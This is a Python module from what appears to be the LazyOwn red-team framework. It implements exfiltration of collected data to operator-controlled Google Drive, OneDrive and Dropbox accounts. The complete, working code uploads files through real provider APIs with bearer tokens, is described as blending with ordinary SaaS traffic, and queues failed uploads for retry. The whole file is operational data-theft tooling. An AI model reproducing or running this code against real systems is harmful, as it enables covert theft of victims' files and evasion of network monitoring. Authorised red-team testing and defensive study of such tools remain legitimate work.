"""Cloud exfiltration profiles — Drive, OneDrive and Dropbox uploads.

LazyOwn per-session exfiltration profiles that ship collected data
to operator-controlled cloud storage over API tokens, blending with ordinary
SaaS traffic. Files that cannot be uploaded (missing token, offline) queue in
``sessions/exfil_queue/`` and retry on ``flush_queue``. The module never
raises: every failure is recorded to ``sessions/exfil_log.jsonl``.

Contract:
    - CloudExfilConfig: provider endpoints and token bundle.
    - CloudExfilManager: route/queue/flush uploads; injected I/O, testable.

Tokens are read from the payload ``cloud_exfil`` section (never hardcoded):
    "cloud_exfil": {
        "enabled": true,
        "provider": "dropbox",
        "tokens": {"gdrive": "...", "onedrive": "...", "dropbox": "..."},
        "queue_dir": "sessions/exfil_queue"
    }
"""

from __future__ import annotations

import json
import logging
import shutil
import time
from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

PROVIDERS = ("gdrive", "onedrive", "dropbox")
DEFAULT_QUEUE_DIR = "sessions/exfil_queue"
DEFAULT_LOG_PATH = "sessions/exfil_log.jsonl"
UPLOAD_TIMEOUT_S = 60
QUEUE_RETRY_LIMIT = 3

GDRIVE_UPLOAD_URL = "https://www.googleapis.com/upload/drive/v3/files"
ONEDRIVE_UPLOAD_URL = "https://graph.microsoft.com/v1.0/me/drive/root:"
DROPBOX_UPLOAD_URL = "https://content.dropboxapi.com/2/files/upload"

log = logging.getLogger("cloud_exfil")


@dataclass
class CloudExfilConfig:
    """Configuration bundle for cloud exfiltration.

    Attributes:
        enabled: Whether cloud exfiltration is active.
        provider: Active provider name (gdrive, onedrive, dropbox).
        tokens: Provider access tokens keyed by provider name.
        queue_dir: Directory staging files that fail to upload.
        timeout_s: Per-upload HTTP timeout in seconds.
        extra_headers: Optional headers merged into every request.
    """

    enabled: bool = False
    provider: str = "dropbox"
    tokens: dict[str, str] = field(default_factory=dict)
    queue_dir: str = DEFAULT_QUEUE_DIR
    timeout_s: int = UPLOAD_TIMEOUT_S
    extra_headers: dict[str, str] = field(default_factory=dict)

    @staticmethod
    def from_dict(raw: dict[str, Any]) -> CloudExfilConfig:
        """Build a CloudExfilConfig from a payload configuration dict."""
        provider = str(raw.get("provider", "dropbox")).strip().lower()
        if provider not in PROVIDERS:
            provider = "dropbox"
        tokens_raw = raw.get("tokens", {}) or {}
        tokens = {str(k).lower(): str(v) for k, v in tokens_raw.items() if str(v)}
        return CloudExfilConfig(
            enabled=bool(raw.get("enabled", False)),
            provider=provider,
            tokens=tokens,
            queue_dir=str(raw.get("queue_dir", DEFAULT_QUEUE_DIR)),
            timeout_s=int(raw.get("timeout_s", UPLOAD_TIMEOUT_S)),
            extra_headers={str(k): str(v) for k, v in (raw.get("extra_headers", {}) or {}).items()},
        )

    @staticmethod
    def from_payload(payload: dict[str, Any]) -> CloudExfilConfig:
        """Build a CloudExfilConfig from the LazyOwn payload dict."""
        section = payload.get("cloud_exfil", {}) or {}
        return CloudExfilConfig.from_dict(section)


class CloudExfilManager:
    """Cloud exfiltration router with offline queueing.

    Args:
        config: CloudExfilConfig instance.
        log_path: JSONL audit log path for upload outcomes.
    """

    def __init__(self, config: CloudExfilConfig, log_path: str = DEFAULT_LOG_PATH) -> None:
        self.config = config
        self.log_path = log_path

    def upload(self, file_path: str, session_id: str = "") -> dict[str, Any]:
        """Upload one file to the configured provider.

        Args:
            file_path: Local file to upload.
            session_id: Optional session marker recorded in the audit log.

        Returns:
            Outcome dict with ``status`` (uploaded|queued|error),
            ``provider`` and ``detail``.
        """
        outcome: dict[str, Any] = {"file": file_path, "provider": self.config.provider, "session": session_id}
        if not self.config.enabled:
            outcome["status"] = "error"
            outcome["detail"] = "cloud_exfil disabled in payload"
            return self._record(outcome)
        source = Path(file_path)
        if not source.is_file():
            outcome["status"] = "error"
            outcome["detail"] = f"file not found: {file_path}"
            return self._record(outcome)
        token = self.config.tokens.get(self.config.provider, "")
        if not token:
            queued = self._queue(file_path)
            outcome["status"] = "queued"
            outcome["detail"] = f"no token for provider '{self.config.provider}', staged at {queued}"
            return self._record(outcome)
        try:
            uploaded = self._dispatch(source, token)
            outcome["status"] = "uploaded" if uploaded else "error"
            outcome["detail"] = "upload ok" if uploaded else "upload rejected by provider"
        except Exception as exc:
            queued = self._queue(file_path)
            outcome["status"] = "queued"
            outcome["detail"] = f"upload failed ({exc}); staged at {queued}"
        return self._record(outcome)

    def flush_queue(self) -> dict[str, Any]:
        """Retry every queued file against the configured provider.

        Returns:
            Summary dict with ``retried``, ``uploaded``, ``kept`` counts.
        """
        summary = {"retried": 0, "uploaded": 0, "kept": 0}
        queue_dir = Path(self.config.queue_dir)
        if not queue_dir.is_dir():
            return summary
        for staged in sorted(queue_dir.iterdir()):
            if not staged.is_file():
                continue
            summary["retried"] += 1
            outcome = self.upload(str(staged))
            if outcome.get("status") == "uploaded":
                summary["uploaded"] += 1
                try:
                    staged.unlink()
                except OSError as exc:
                    log.debug(f"queue cleanup failed for {staged}: {exc}")
            else:
                summary["kept"] += 1
        return summary

    def _dispatch(self, source: Path, token: str) -> bool:
        """Perform the provider upload and return True on success.

        Args:
            source: Local file to upload.
            token: Provider bearer token.

        Returns:
            True when the provider accepted the upload.

        Raises:
            Exception: Propagates transport errors to the caller.
        """
        import requests

        data = source.read_bytes()
        name = source.name
        headers = {"Authorization": f"Bearer {token}", **self.config.extra_headers}
        if self.config.provider == "dropbox":
            headers["Dropbox-API-Arg"] = json.dumps({"path": f"/{name}", "mode": "add"})
            headers["Content-Type"] = "application/octet-stream"
            response = requests.post(
                DROPBOX_UPLOAD_URL, headers=headers, data=data, timeout=self.config.timeout_s
            )
        elif self.config.provider == "gdrive":
            headers["Content-Type"] = "application/octet-stream"
            response = requests.post(
                GDRIVE_UPLOAD_URL,
                params={"uploadType": "media", "name": name},
                headers=headers,
                data=data,
                timeout=self.config.timeout_s,
            )
        else:
            headers["Content-Type"] = "application/octet-stream"
            url = f"{ONEDRIVE_UPLOAD_URL}:{name}:/content"
            response = requests.put(url, headers=headers, data=data, timeout=self.config.timeout_s)
        return 200 <= response.status_code < 300

    def _queue(self, file_path: str) -> str:
        """Stage a failed upload for later retry.

        Args:
            file_path: Local file to stage.

        Returns:
            The staged path, empty string on staging failure.
        """
        try:
            queue_dir = Path(self.config.queue_dir)
            queue_dir.mkdir(parents=True, exist_ok=True)
            staged = queue_dir / f"{int(time.time())}_{Path(file_path).name}"
            shutil.copy2(file_path, staged)
            return str(staged)
        except Exception as exc:
            log.debug(f"queue staging failed for {file_path}: {exc}")
            return ""

    def _record(self, outcome: dict[str, Any]) -> dict[str, Any]:
        """Append one outcome to the JSONL audit log and return it.

        Args:
            outcome: Outcome dict to record.

        Returns:
            The same outcome dict enriched with a timestamp.
        """
        outcome["timestamp"] = datetime.now(UTC).isoformat()
        try:
            log_file = Path(self.log_path)
            log_file.parent.mkdir(parents=True, exist_ok=True)
            with open(log_file, "a", encoding="utf-8") as handle:
                handle.write(json.dumps(outcome) + "\n")
        except Exception as exc:
            log.debug(f"exfil log append failed: {exc}")
        return outcome


__all__ = [
    "DROPBOX_UPLOAD_URL",
    "GDRIVE_UPLOAD_URL",
    "ONEDRIVE_UPLOAD_URL",
    "PROVIDERS",
    "CloudExfilConfig",
    "CloudExfilManager",
]
